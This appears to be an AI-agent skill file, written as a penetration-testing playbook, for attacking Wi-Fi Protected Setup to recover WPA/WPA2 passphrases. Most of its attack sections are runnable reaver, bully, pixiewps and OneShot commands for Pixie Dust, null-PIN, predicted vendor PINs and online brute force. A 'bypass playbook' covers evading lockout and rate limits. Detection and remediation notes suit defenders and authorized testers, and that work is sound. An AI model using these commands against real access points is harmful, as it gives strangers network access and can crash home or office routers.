---
name: godmode-wps
description: "Attack Wi-Fi Protected Setup (WPS) in authorized assessments to recover the WPA/WPA2 PSK via the 8-digit PIN: the Pixie Dust offline attack (pixiewps via reaver/bully/OneShot) that exploits weak E-S1/E-S2 nonce entropy in vulnerable chipsets, online PIN brute force against the split 7+1-digit checksum keyspace, the null-PIN flaw, and vendor/known-default PIN prediction (ComputePIN/EasyBox/Arcadyan). Covers wash enumeration, WPS lockout handling, clientless OneShot (no monitor mode), and when WPS beats cracking the handshake. Load when wash/airodump shows an AP with WPS enabled (and not permanently locked) and you want the PSK via WPS rather than handshake capture. See arsenal.md and bypasses.md."
version: "1.2.0"
last_verified: "2026-12-25"
category: wireless
surface: "Wi-Fi WPS (WPA/WPA2-Personal)"
severity: high
difficulty: intermediate
triggers:
  - "wps attack"
  - "pixie dust"
  - "pixiewps"
  - "reaver"
  - "bully"
  - "wps pin brute force"
  - "wps null pin"
  - "recover psk via wps"
tags:
  - wireless
  - wps
  - pixie-dust
  - pin-brute
  - psk-recovery
mitre:
  - T1110.001
  - T1110.002
  - T1040
capec:
  - CAPEC-112
  - CAPEC-49
cwe:
  - CWE-330
  - CWE-331
  - CWE-521
  - CWE-287
tools:
  - reaver
  - bully
  - pixiewps
  - wash
  - airodump-ng
prerequisites:
  - godmode-rules-of-engagement
  - godmode-wifi-recon
related:
  - godmode-wifi
  - godmode-wpa2-psk
  - godmode-evil-twin
authorization: required
sources:
  - title: "pixiewps — project (offline WPS PIN recovery)"
    url: "https://github.com/wiire-a/pixiewps"
    kind: tool
  - title: "pixiewps — FAQ / how it works"
    url: "https://github.com/wiire-a/pixiewps/wiki/FAQ"
    kind: tool
  - title: "reaver-wps-fork-t6x (reaver + wash + pixiewps integration)"
    url: "https://github.com/t6x/reaver-wps-fork-t6x"
    kind: tool
  - title: "Dominique Bongard — Offline bruteforce attack on WPS (Pixie Dust, 2014)"
    url: "https://archive.org/details/2014-bongard-pixie-dust"
    date: "2014-08"
    kind: talk
  - title: "Kali — pixiewps tool documentation"
    url: "https://www.kali.org/tools/pixiewps/"
    kind: docs
  - title: "HackTricks — Pentesting Wifi (WPS)"
    url: "https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-wifi"
    kind: research
  - title: "OneShot — WPS Pixie Dust / PIN attacks without monitor mode (wpa_supplicant)"
    url: "https://github.com/drygdryg/OneShot"
    kind: tool
  - title: "bully (kimocoder fork) — WPS brute/Pixie Dust engine"
    url: "https://github.com/kimocoder/bully"
    kind: tool
  - title: "Kali — bully tool documentation"
    url: "https://www.kali.org/tools/bully/"
    kind: docs
  - title: "Kali — reaver (wash) tool documentation"
    url: "https://www.kali.org/tools/reaver/"
    kind: docs
  - title: "reaver-wps-fork-t6x option parser and usage (session, delays)"
    url: "https://github.com/t6x/reaver-wps-fork-t6x/blob/master/src/argsparser.c"
    kind: tool
---

# Wi-Fi Protected Setup (WPS) — PIN & Pixie Dust Attacks

WPS was meant to make joining a Wi-Fi network easy; instead it added a parallel, often-weaker path to the WPA/WPA2 PSK. The external-registrar PIN method authenticates with an **8-digit PIN** (really 7 digits + 1 checksum) that is validated in **two halves**, collapsing the keyspace from 10^7 to ~**11,000** guesses — and worse, many chipsets generate the protocol nonces with so little entropy that the PIN can be recovered **offline from a single exchange** (Pixie Dust). When WPS is enabled and not permanently locked, it is frequently the fastest route to the PSK — faster than cracking a captured handshake (`godmode-wpa2-psk`).

> **Authorization & RF:** WPS attacks **transmit** (EAPOL/WPS exchanges, sometimes deauth) and can lock out or crash fragile APs — explicitly authorized targets only, and be ready for AP WPS lockouts. Recovering the PSK grants full network access; stay in scope. See `godmode-rules-of-engagement` and `godmode-wifi`.

## Quick Workflow

1. **Enumerate WPS** (`godmode-wifi-recon`): `wash -i wlan0mon` → note BSSID, channel, WPS version, and **Locked** status.
2. **Try Pixie Dust first** (offline, fast, quiet) — one exchange; if the chipset is vulnerable, PIN in seconds–minutes.
3. **If Pixie fails**, consider **null-PIN** and **known/predicted vendor PINs** (near-zero cost).
4. **Online PIN brute** only if the above fail and the AP isn't rate-limiting/locking — slow and noisy.
5. **Recover the PSK** (reaver prints the WPA PSK once the PIN is found).
6. **Prove impact** (authorized connect) and **report** (disable WPS).

---

## Enumeration

```bash
# list WPS-capable APs and whether WPS is LOCKED (locked = online brute won't work; Pixie may still)
sudo wash -i wlan0mon
# columns: BSSID | Ch | RSSI | WPS Version | WPS Locked | ESSID
# WPS 1.0 and some 2.0 APs are candidates; "Locked: Yes" blocks online PIN brute
```

Pick targets where `Locked = No` (online brute viable) — but note Pixie Dust uses a single transaction and can work even on some rate-limited APs.

---

## Attack 1 — Pixie Dust (offline, preferred)

Discovered by Dominique Bongard (2014). The WPS registration exchange includes two hashes (E-Hash1, E-Hash2) computed from secret nonces **E-S1** and **E-S2**. On vulnerable chipsets (Ralink, Broadcom, Realtek, and others with weak/known PRNG state), E-S1/E-S2 are predictable (often zero, or derived from a weak seed), so **pixiewps** can brute-force them **offline** and recover the PIN from a single captured exchange — no 11,000-guess online grind.

```bash
# reaver drives the WPS exchange AND runs pixiewps automatically (-K / --pixie-dust)
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -K 1 -vvv
#   -K 1  : attempt Pixie Dust
#   on success reaver recovers the PIN, then the WPA PSK

# bully equivalent
sudo bully -b <BSSID> -c <CH> -d wlan0mon        # -d = pixiewps/pixie-dust mode

# manual: capture the exchange values, then feed pixiewps directly
#   (reaver -vvv prints PKE, PKR, E-Hash1, E-Hash2, AuthKey, E-Nonce, R-Nonce)
pixiewps -e <PKE> -r <PKR> -s <E-Hash1> -z <E-Hash2> -a <AuthKey> -n <E-Nonce>
```

Pixie is fast (seconds–minutes), quiet (one transaction), and often survives AP rate-limiting. It only works on **vulnerable chipsets**, so it either works quickly or not at all — try it first.

---

## Attack 2 — Null PIN

Some APs (certain firmware) accept an **empty/null PIN** for the external registrar, authenticating instantly:

```bash
# reaver with an empty pin
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -p '' -vvv
```

Near-zero cost — worth a single attempt before any brute force.

---

## Attack 3 — Known / Predicted (Vendor) PINs

Many vendors derive the default WPS PIN from the BSSID/serial (e.g. **ComputePIN**, **EasyBox**, **Arcadyan** algorithms). Tools ship databases/generators of these:

```bash
# reaver fork and tools like "wps-pin"/"OneShot" compute likely PINs from the BSSID
# try a short list of predicted/default PINs before a full brute
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -p <PREDICTED_PIN> -vvv
```

A correct guess is instant; this costs only a few attempts and dodges lockout.

---

## Attack 4 — Online PIN Brute Force (last resort)

Exploits the split-half validation: the AP reveals whether the **first 4 digits** are correct (via a distinct NACK), then you brute the **last 3** (+ checksum). Worst case ~**11,000** attempts, not 10^7.

```bash
# resumable online brute; reaver saves state so you can continue after a lockout
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -vvv
#   useful flags:
#   -d <sec>   delay between attempts (reduce lockouts)
#   -t <sec>   receive timeout
#   -l <sec>   lockout wait when the AP rate-limits
#   -N         don't send NACK packets (some APs)
#   --dh-small/-S  small DH keys (faster on some APs)
#   reaver stores session -> resume later from where it stopped
sudo bully -b <BSSID> -c <CH> wlan0mon           # alternative engine
```

Online brute is **slow (hours–days)** and **noisy**, and modern APs lock WPS after a few failures. Only after Pixie/null/predicted have failed and the AP tolerates it.

---

## Command Arsenal

Curated set across the four WPS paths. The **exhaustive** version — full reaver/bully flag matrices, manual `pixiewps` invocation from captured values, OneShot clientless flow, vendor default-PIN generators, and lockout-recovery tactics — is in [`arsenal.md`](arsenal.md). Attack only sanctioned BSSIDs; WPS hammering can crash fragile APs.

```bash
# --- 0. enumerate (BSSID | Ch | WPS version | Locked | ESSID) ---
sudo wash -i wlan0mon                                  # Locked: Yes blocks ONLINE brute; Pixie may still work

# --- 1. Pixie Dust first (offline, seconds-minutes, one exchange, chipset-dependent) ---
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -K 1 -vvv   # drives exchange + runs pixiewps
sudo bully -b <BSSID> -c <CH> -d wlan0mon              # bully equivalent (-d = pixie-dust)
#   manual solve from reaver -vvv values:
pixiewps -e <PKE> -r <PKR> -s <E-Hash1> -z <E-Hash2> -a <AuthKey> -n <E-Nonce>

# --- 2. clientless, no monitor mode (OneShot via wpa_supplicant) ---
sudo python3 oneshot.py -i wlan0 -b <BSSID> -K          # -K = pixie dust; no airmon needed

# --- 3. near-zero-cost checks before any brute ---
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -p '' -vvv            # null PIN
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -p <PREDICTED_PIN> -vvv  # ComputePIN/EasyBox/Arcadyan default

# --- 4. online PIN brute (last resort; resumable; respects lockout) ---
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -d 15 -l 300 -vvv    # -d delay, -l lockout wait
# on success reaver prints the WPS PIN and the WPA PSK -> authorized connect -> report "disable WPS"
```

---

## Current Techniques & Recent CVEs

| Date | Technique | Applies to | Notes |
|---|---|---|---|
| 2025 | **bully (kimocoder fork)** actively maintained; Kali docs refreshed | modern Kali | current engine alongside reaver-wps-fork-t6x; verify version with the repo/Kali page |
| ongoing | **OneShot** — clientless Pixie/brute/PIN-prediction via `wpa_supplicant` | no monitor-mode adapters | runs WPS attacks without airmon/monitor mode; handy on constrained hardware |
| 2014-08 | **Pixie Dust** (offline nonce brute) | APs with weak E-S1/E-S2 PRNG (many Ralink/Broadcom/Realtek) | Bongard; collapses PIN recovery to seconds–minutes offline; survives most rate-limiting |
| ongoing | **Split 7+1 keyspace online brute** (~11k) | WPS external registrar, not locked | reaver/bully; defeated by lockout/rate-limit |
| ongoing | **Null-PIN & vendor-default/ComputePIN/EasyBox/Arcadyan prediction** | specific firmware/vendors | near-zero-cost checks before brute; a correct guess is instant and dodges lockout |
| note | **WPS not applicable to WPA3-SAE** | WPS is a WPA/WPA2-era feature | WPA3 uses Wi-Fi Easy Connect (DPP) instead — see `godmode-wpa3-sae` |

No fabricated CVEs: Pixie Dust is a **class** of weak-PRNG implementation flaws across many devices rather than a single CVE (early public tracking used US-CERT **VU#723755** for the WPS PIN brute-force design weakness). Cite the specific vendor/firmware advisory when reporting an affected model; do not invent a CVE number.

## Proving Impact (Safe PoC)

- The PoC is the **recovered WPS PIN and the WPA PSK** reaver prints — demonstrate an authorized connection to the SSID, screenshot the reaver output (PIN + PSK) with a timestamp.
- Do not reconfigure the AP or stay associated beyond proof; disconnect after.
- Note that recovering the PIN means the PSK **cannot be fixed by changing the passphrase alone** — the PIN path persists until WPS is disabled (strong remediation point).

## Bypass Playbook & OPSEC

Each WPS defense mapped to whether it actually closes the path. Cross-cutting Wi-Fi controls are in the umbrella `godmode-wifi/bypasses.md`; WPS-specific depth (lockout recovery, signal/retry tuning, chipset vulnerability notes) is in [`bypasses.md`](bypasses.md). Authorized/owned-lab only; WPS hammering can DoS cheap routers.

| Defense | What it blocks | Bypass / reality |
|---|---|---|
| **WPS lockout / rate-limit** (fail counter) | online PIN brute | **Pixie Dust** uses a single exchange and often works anyway; try it first. For brute, `-d`/`-l`/`-r x:y` pacing, and re-running reaver restores the saved session (`-s <file>`); some APs auto-unlock after a timeout, others only on reboot |
| **Strong random PSK** | handshake cracking (`godmode-wpa2-psk`) | irrelevant to WPS — the PIN recovers the PSK regardless of its strength. WPS is often the *faster* path precisely here |
| **CSPRNG nonces (patched firmware)** | Pixie Dust | E-S1/E-S2 no longer predictable → Pixie fails; fall back to null-PIN / prediction / online brute |
| **PBC-only (push-button), registrar PIN off** | external-registrar PIN method | no PIN to attack — the correct config; report WPS-PIN as disabled |
| **WPS disabled entirely** | all WPS paths | nothing to attack — the only complete fix; report as a working control |
| **Weak signal / timeouts** | your own reliability | false "not vulnerable"; get closer / better antenna before concluding (`godmode-wifi-recon`) |

## Detection / Defender View

- **WPS registration floods:** many EAP-WSC / M1–M7 exchanges from one client, or repeated WPS auth failures → WIDS/AP logs; APs increment a WPS failure counter and **lock WPS** (the visible defense).
- **AP lockout events** in logs are a direct indicator of an online brute (reaver/bully).
- **Pixie Dust is quiet** — a single, normal-looking registration exchange — so it's hard to catch in flight; detection is weak, prevention (disable WPS) is the answer.
- **Deauth** (if used to free the channel) shows the usual deauth signature.
- Enterprise WIPS (Cisco/Aruba/Mist) can flag the presence of WPS itself as a policy violation.

## Remediation

- **Disable WPS entirely** — the only complete fix (covers Pixie Dust, null-PIN, prediction, and brute). The external-registrar PIN method especially must be off.
- If WPS is truly required for provisioning, use **push-button (PBC) only**, time-limited, and never the always-on PIN registrar.
- **Patch firmware** so nonces use a proper CSPRNG (mitigates Pixie Dust) — but disabling WPS is still preferred.
- **AP lockout/rate-limiting** slows online brute but does **not** stop Pixie Dust — don't rely on it.
- Pair with **strong PSK + PMF** and consider **WPA3** (no WPS; uses DPP/Easy Connect).

## Engagement Cheatsheet

```bash
# enumerate
sudo wash -i wlan0mon
# 1. Pixie Dust first (offline, fast)
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -K 1 -vvv
# 2. null-PIN
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -p '' -vvv
# 3. predicted/vendor-default PIN
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -p <PREDICTED_PIN> -vvv
# 4. online brute (last resort, resumable)
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -d 15 -l 300 -vvv
# on success: reaver prints the WPS PIN and the WPA PSK -> authorized connect -> report "disable WPS"
```

## Pitfalls & OPSEC

- **Try Pixie Dust first** — it's offline, fast, quiet, and chipset-dependent (works quickly or not at all). Don't start with the online brute.
- **Lockouts:** online brute trips AP WPS lockout fast; use `-d`/`-l` delays, respect it, and resume later. Some APs lock permanently until reboot.
- **Fragile APs:** heavy WPS hammering can crash/DoS cheap routers — unintended availability impact; go gently and only in scope.
- **Locked WPS** blocks online brute but **Pixie Dust may still work** (single transaction) — still worth one attempt.
- **Signal quality matters** — WPS exchanges are chatty; weak RSSI causes timeouts and false "not vulnerable" results. Get closer / better antenna (`godmode-wifi-recon`).
- **WPA3 has no WPS** — don't look for it on SAE-only networks.

## Key References

- ATT&CK: T1110.001 (Password Guessing), T1110.002 (Password Cracking), T1040 (Network Sniffing); CWE-330/331 (insufficient randomness), CWE-521, CWE-287; CAPEC-112/49.
- pixiewps — https://github.com/wiire-a/pixiewps  (FAQ: https://github.com/wiire-a/pixiewps/wiki/FAQ)
- reaver-wps-fork-t6x — https://github.com/t6x/reaver-wps-fork-t6x
- Bongard — Offline bruteforce attack on WPS (Pixie Dust, 2014) — https://archive.org/details/2014-bongard-pixie-dust
- OneShot (clientless WPS) — https://github.com/drygdryg/OneShot · bully (kimocoder) — https://github.com/kimocoder/bully
- Kali — pixiewps — https://www.kali.org/tools/pixiewps/ · reaver/wash — https://www.kali.org/tools/reaver/
- HackTricks — Pentesting Wifi — https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-wifi
- Full command arsenal: [`arsenal.md`](arsenal.md) · WPS-specific bypass/OPSEC: [`bypasses.md`](bypasses.md)
- reaver-wps-fork-t6x option parser and usage (session, delays) — https://github.com/t6x/reaver-wps-fork-t6x/blob/master/src/argsparser.c
